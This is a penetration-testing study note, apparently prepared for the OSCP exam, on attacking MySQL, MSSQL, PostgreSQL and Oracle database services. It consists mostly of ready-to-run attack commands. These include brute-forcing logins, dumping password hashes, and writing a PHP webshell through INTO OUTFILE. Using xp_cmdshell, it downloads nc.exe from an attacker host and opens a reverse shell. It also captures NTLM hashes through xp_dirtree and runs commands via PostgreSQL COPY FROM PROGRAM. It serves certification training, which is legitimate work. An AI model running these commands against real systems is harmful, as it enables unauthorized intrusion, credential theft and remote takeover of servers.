---
tags: [oscp, services, databases, mysql, mssql, postgresql, oracle]
aliases: [Databases, MySQL, MSSQL, PostgreSQL, Oracle, Port 3306, Port 1433, Port 5432, Port 1521]
---

# :LiDatabase: Databases — MySQL / MSSQL / PostgreSQL / Oracle

Back to [[00 - Service Enumeration MOC]]

DB services often hold **credentials** (reuse!) and sometimes allow **command execution** → shell. Ports: MySQL **3306**, MSSQL **1433**, PostgreSQL **5432**, Oracle **1521**.

---

## :LiFish: MySQL / MariaDB (3306)

### Enumerate & connect
```bash
nmap -p3306 -sV --script mysql-info,mysql-empty-password,mysql-users <TARGET>

:: prompts for password
mysql -h <TARGET> -u root -p

mysql -h <TARGET> -u root -p'password'

mysql -h <TARGET> -u root --skip-ssl -e "show databases;"
```
### Inside
```sql
show databases;

use <db>; show tables;

select * from users;

:: password hashes
select user,authentication_string from mysql.user;
```
### Attacks
```bash
:: brute (careful)
hydra -l root -P rockyou.txt mysql://<TARGET>

nxc mysql <TARGET> -u root -p passwords.txt
```
- **Read files** (if `FILE` priv): `SELECT LOAD_FILE('/etc/passwd');`
- **Write webshell** (if `secure_file_priv` allows + you know webroot):
```sql
SELECT '<?php system($_GET["c"]); ?>' INTO OUTFILE '/var/www/html/sh.php';
```
- UDF `sys_exec` command execution (advanced).

---

## :LiAppWindow: MSSQL (1433)

### Enumerate & connect
```bash
nmap -p1433 -sV --script ms-sql-info,ms-sql-ntlm-info,ms-sql-empty-password <TARGET>

:: impacket client
mssqlclient.py <user>:<pass>@<TARGET> -windows-auth

mssqlclient.py DOMAIN/user:pass@<TARGET> -windows-auth

:: netexec
nxc mssql <TARGET> -u sa -p pass --local-auth
```
### Command execution via xp_cmdshell (the win)
```sql
:: inside mssqlclient.py
enable_xp_cmdshell

xp_cmdshell whoami

EXEC xp_cmdshell 'powershell -c "iwr http://<KALI>/nc.exe -outfile C:\Windows\Temp\nc.exe"';

EXEC xp_cmdshell 'C:\Windows\Temp\nc.exe <KALI> 443 -e cmd.exe';
```
```bash
:: one-shot cmd
nxc mssql <TARGET> -u sa -p pass -x "whoami"
```
### Other MSSQL tricks
- **Capture/relay NTLM**: `xp_dirtree \\<KALI>\share` → Responder grabs the SQL service account's Net-NTLMv2 → crack ([[00 - Password Attacks MOC|Password Attacks]]).
- **Impersonation / linked servers** (advanced AD paths).

---

## :LiHardDrive: PostgreSQL (5432)

```bash
nmap -p5432 -sV --script pgsql-brute <TARGET>

:: default db
psql -h <TARGET> -U postgres -d postgres

:: (if supported)
nxc postgres <TARGET> -u postgres -p pass
```
```sql
:: list databases
\l

:: list tables
\dt

:: list roles
\du

:: password hashes (superuser)
SELECT * FROM pg_shadow;
```
- **Command execution** (superuser): `COPY ... FROM PROGRAM 'id';` (modern), or `CREATE FUNCTION ... ` for older versions.
```sql
CREATE TABLE cmd(o text); COPY cmd FROM PROGRAM 'id'; SELECT * FROM cmd;
```

---

## :LiDiamond: Oracle (1521)

```bash
nmap -p1521 -sV --script oracle-sid-brute,oracle-enum-users <TARGET>

:: odat — the Oracle attack toolkit
odat all -s <TARGET> -p 1521

:: find the SID first
odat sidguesser -s <TARGET> -p 1521

odat passwordguesser -s <TARGET> -p 1521 -d <SID>

:: connect
sqlplus user/pass@<TARGET>:1521/<SID>
```
Oracle paths: default creds (`scott/tiger`, `system/manager`), then `odat` for file read/write and command execution.

---

## :LiTriangleAlert: Common errors & fixes

> [!bug] MySQL `Host '<ip>' is not allowed to connect`
> The server only allows localhost. You'll need local access (via a shell on the box) — not remotely exploitable. Pivot/tunnel to it.

> [!bug] MySQL `SSL connection error`
> Add `--skip-ssl` or `--ssl-mode=DISABLED`.

> [!bug] MSSQL `xp_cmdshell` disabled / `blocked by ... configuration`
> Enable it (needs sysadmin): `enable_xp_cmdshell` in mssqlclient, or `EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;`. If you're not sysadmin, try impersonation or NTLM capture instead.

> [!bug] `INTO OUTFILE` denied (`--secure-file-priv`)
> MySQL restricts file writes to a specific dir (or none). Check `SELECT @@secure_file_priv;`. If `NULL`, writes are disabled — use creds for reuse instead.

> [!bug] Don't know the Oracle SID
> `odat sidguesser` first; everything needs the SID.

## :LiWrench: Tools
`mysql`, `mssqlclient.py` (impacket), `psql`, `sqlplus`, `odat`, `nxc mssql`, `hydra`, `nmap` db scripts, Responder (NTLM capture).

## :LiRepeat: Next
DB creds → **reuse** on system users/SSH/SMB ([[00 - Password Attacks MOC|Password Attacks]]). Command exec → shell → [[00 - Windows PrivEsc MOC|Windows PrivEsc]] / [[00 - Linux PrivEsc MOC|Linux PrivEsc]].
